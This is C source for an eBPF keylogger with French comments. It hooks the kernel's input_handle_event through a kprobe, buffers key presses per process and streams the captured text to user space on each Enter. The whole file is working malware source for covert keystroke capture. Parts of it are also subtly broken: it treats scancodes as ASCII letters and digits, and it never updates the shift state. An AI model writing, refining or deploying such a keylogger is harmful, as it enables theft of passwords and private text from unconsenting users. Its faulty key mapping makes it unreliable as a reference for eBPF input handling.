#include <linux/bpf.h>
#include <linux/ptrace.h>
#include <linux/input.h>
#include <linux/keyboard.h>
#include <linux/kernel.h>
#include <linux/sched.h>
#include <linux/types.h>
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>

#include "keylogger.h"

typedef __u32 u32;

char LICENSE[] SEC("license") = "Dual BSD/GPL";

#define MAX_MSG_SIZE 32

// Structure du tampon circulaire
struct msg_buffer {
    char msg[MAX_MSG_SIZE];  // Tableau pour stocker les caractères
    unsigned int head;       // Index de l'élément à écrire (en unsigned)
    unsigned int tail;       // Index du premier élément à lire (en unsigned)
};

struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, u32);
    __type(value, struct msg_buffer);
} msg_buffers SEC(".maps");

struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, u32);
    __type(value, int);
} capslock_state SEC(".maps");

struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, u32);
    __type(value, int);
} shift_state SEC(".maps");

struct {
    __uint(type, BPF_MAP_TYPE_PERF_EVENT_ARRAY);
    __uint(key_size, sizeof(u32));
    __uint(value_size, sizeof(u32));
} events SEC(".maps");

struct log_event {
    u32 pid;
    char msg[MAX_MSG_SIZE];
};



// Fonction pour initialiser un tampon circulaire
static inline int init_buffer(struct msg_buffer *msg_buf) {
    msg_buf->head = 0;
    msg_buf->tail = 0;
    return 0;
}

// Fonction pour ajouter un caractère dans le tampon circulaire
static inline int add_to_buffer(struct msg_buffer *msg_buf, char key) {
    // Get current head with bounds check
    unsigned int head = msg_buf->head;
    if (head >= MAX_MSG_SIZE) {
        head = 0;
    }
    
    // Safe access to buffer with explicit bounds check
    msg_buf->msg[head] = key;
    
    // Update head with bounds check
    head = (head + 1);
    if (head >= MAX_MSG_SIZE) {
        head = 0;
    }
    msg_buf->head = head;

    // Check if buffer is full
    unsigned int tail = msg_buf->tail;
    if (tail >= MAX_MSG_SIZE) {
        tail = 0;
    }
    
    if (head == tail) {
        // Increment tail with bounds check
        tail = (tail + 1);
        if (tail >= MAX_MSG_SIZE) {
            tail = 0;
        }
        msg_buf->tail = tail;
    }
    
    return 0;
}
// Fonction pour supprimer un caractère du tampon circulaire (déplacement de "tail")

static inline int remove_from_buffer(struct msg_buffer *msg_buf) {
    // Get current head and tail with bounds check
    unsigned int head = msg_buf->head;
    unsigned int tail = msg_buf->tail;
    
    if (head >= MAX_MSG_SIZE) head = 0;
    if (tail >= MAX_MSG_SIZE) tail = 0;
    
    if (tail != head) {  // If the buffer is not empty
        // Increment tail with bounds check
        tail = (tail + 1);
        if (tail >= MAX_MSG_SIZE) {
            tail = 0;
        }
        msg_buf->tail = tail;
    }
    
    return 0;
}
// Fonction pour lire le caractère à l'index "tail"
static inline unsigned char read_from_buffer(struct msg_buffer *msg_buf, int index) {
    unsigned int idx;

    if (msg_buf->head == msg_buf->tail) {
        return 0;
    }
    if (index == -1) {
        idx = msg_buf->tail;
    } else {
        idx = (unsigned int)index;
    }
    if (idx >= MAX_MSG_SIZE) {
        return 0;
    }
    return (unsigned char)msg_buf->msg[idx];
}

static inline int clear_buffer(struct msg_buffer *msg_buf) {
    init_buffer(msg_buf);  // Réinitialise le tampon
    return 0;
}

//static inline int display_buffer(struct msg_buffer *msg_buf) {
//    for (unsigned int i = msg_buf->tail; i != msg_buf->head; i = (i + 1) % MAX_MSG_SIZE) {
//        bpf_trace_printk("%c", read_from_buffer(msg_buf, i));  // Affiche chaque caractère
//    }
//    return 0;
//}

 static inline int display_buffer(struct pt_regs *ctx, struct msg_buffer *msg_buf, u32 pid) {
      
      struct log_event event = {};
      event.pid = pid;
      
      unsigned int head = msg_buf->head;
      unsigned int tail = msg_buf->tail;

      if (head >= MAX_MSG_SIZE) head = 0;
      if (tail >= MAX_MSG_SIZE) tail = 0;
    
      unsigned int i = tail;
      unsigned int j = 0;

      while (i != head && j < MAX_MSG_SIZE - 1) {
          if (i < MAX_MSG_SIZE) {
              unsigned char c = msg_buf->msg[i];
              if (j < MAX_MSG_SIZE) {
                  event.msg[j] = c;
                  j++;
              }
          }
          i++;
          if (i >= MAX_MSG_SIZE) i = 0;
      }
      if (j < MAX_MSG_SIZE) {
          event.msg[j] = '\0';
      }
      bpf_perf_event_output(ctx, &events, BPF_F_CURRENT_CPU, &event, sizeof(event));
     return 0;
 }


// Fonction qui gère les actions à effectuer en fonction de la touche capturée
static inline int handle_key_event(struct pt_regs *ctx, struct msg_buffer *msg_buf, int key, int *capslock, int *shift) {
    // Si Capslock ou Shift est activé, on convertit la lettre en majuscule
    int is_uppercase = (*capslock || *shift);
    
    if (msg_buf->head >= MAX_MSG_SIZE) msg_buf->head = 0;
    if (msg_buf->tail >= MAX_MSG_SIZE) msg_buf->tail = 0;
    
    switch (key) {
        // Gestion des caractères alphabétiques (majuscule ou minuscule)
        case KEY_A ... KEY_Z:
            // Si Capslock ou Shift est activé, on ajoute une majuscule
            if (is_uppercase) {
                add_to_buffer(msg_buf, key);  // Ajouter directement la lettre majuscule
            } else {
                add_to_buffer(msg_buf, key + 'a' - 'A');  // Convertir en minuscule
            }
            break;

        // Gestion des chiffres et symboles spéciaux
        case KEY_1 ... KEY_9:
        case KEY_COMMA:
        case KEY_DOT:
        case KEY_MINUS:
        case KEY_EQUAL:
        case KEY_SPACE:
            add_to_buffer(msg_buf, key);
            break;

        // Gestion de la touche BACKSPACE (supprimer la dernière entrée)
        case KEY_BACKSPACE:
            remove_from_buffer(msg_buf);
            break;

        // Gestion de la touche TAB (effacer tout le tampon)
        case KEY_TAB:
            clear_buffer(msg_buf);
            break;

        // Gestion de la touche ENTER (afficher le tampon)
        case KEY_ENTER:
             display_buffer(ctx, msg_buf, bpf_get_current_pid_tgid() >> 32);
            //display_buffer(msg_buf);
            break;


        // Gestion de la touche CAPSLOCK (toggle majuscule/minuscule)
        case KEY_CAPSLOCK:
            *capslock = !*capslock;  // Inverser l'état de Capslock
            break;

    }
    return 0;
}



SEC("kprobe/input_handle_event")
int wait_for_key_event(struct pt_regs *ctx) {
    u32 pid = bpf_get_current_pid_tgid() >> 32;

    // Récupération des arguments de input_handle_event
    unsigned int type = (unsigned int)PT_REGS_PARM2(ctx);
    unsigned int code = (unsigned int)PT_REGS_PARM3(ctx);
    int value = (int)PT_REGS_PARM4(ctx);

    // On ne s'intéresse qu'aux pressions de touches clavier (EV_KEY, value == 1)
    if (type != EV_KEY || value != 1) {
        return 0;
    }

    // Récupérer ou initialiser le buffer
    struct msg_buffer *buf = bpf_map_lookup_elem(&msg_buffers, &pid);
    if (!buf) {
        struct msg_buffer new_buf = {};
        init_buffer(&new_buf); //If remove
        bpf_map_update_elem(&msg_buffers, &pid, &new_buf, BPF_ANY);
        buf = bpf_map_lookup_elem(&msg_buffers, &pid);
        if (!buf)
            return 0;
    }

    if (buf->head >= MAX_MSG_SIZE || buf->tail >= MAX_MSG_SIZE) {
        buf->head = 0;
        buf->tail = 0;
    }

    // Récupérer ou initialiser les états capslock / shift
    int zero = 0;
    int *caps = bpf_map_lookup_elem(&capslock_state, &pid);
    if (!caps) {
        bpf_map_update_elem(&capslock_state, &pid, &zero, BPF_ANY);
        caps = bpf_map_lookup_elem(&capslock_state, &pid);
    }

    int *shift = bpf_map_lookup_elem(&shift_state, &pid);
    if (!shift) {
        bpf_map_update_elem(&shift_state, &pid, &zero, BPF_ANY);
        shift = bpf_map_lookup_elem(&shift_state, &pid);
    }

    // Traitement de la touche
    if (caps && shift && buf) {
        handle_key_event(ctx, buf, code, caps, shift);
    }

    return 0;
}
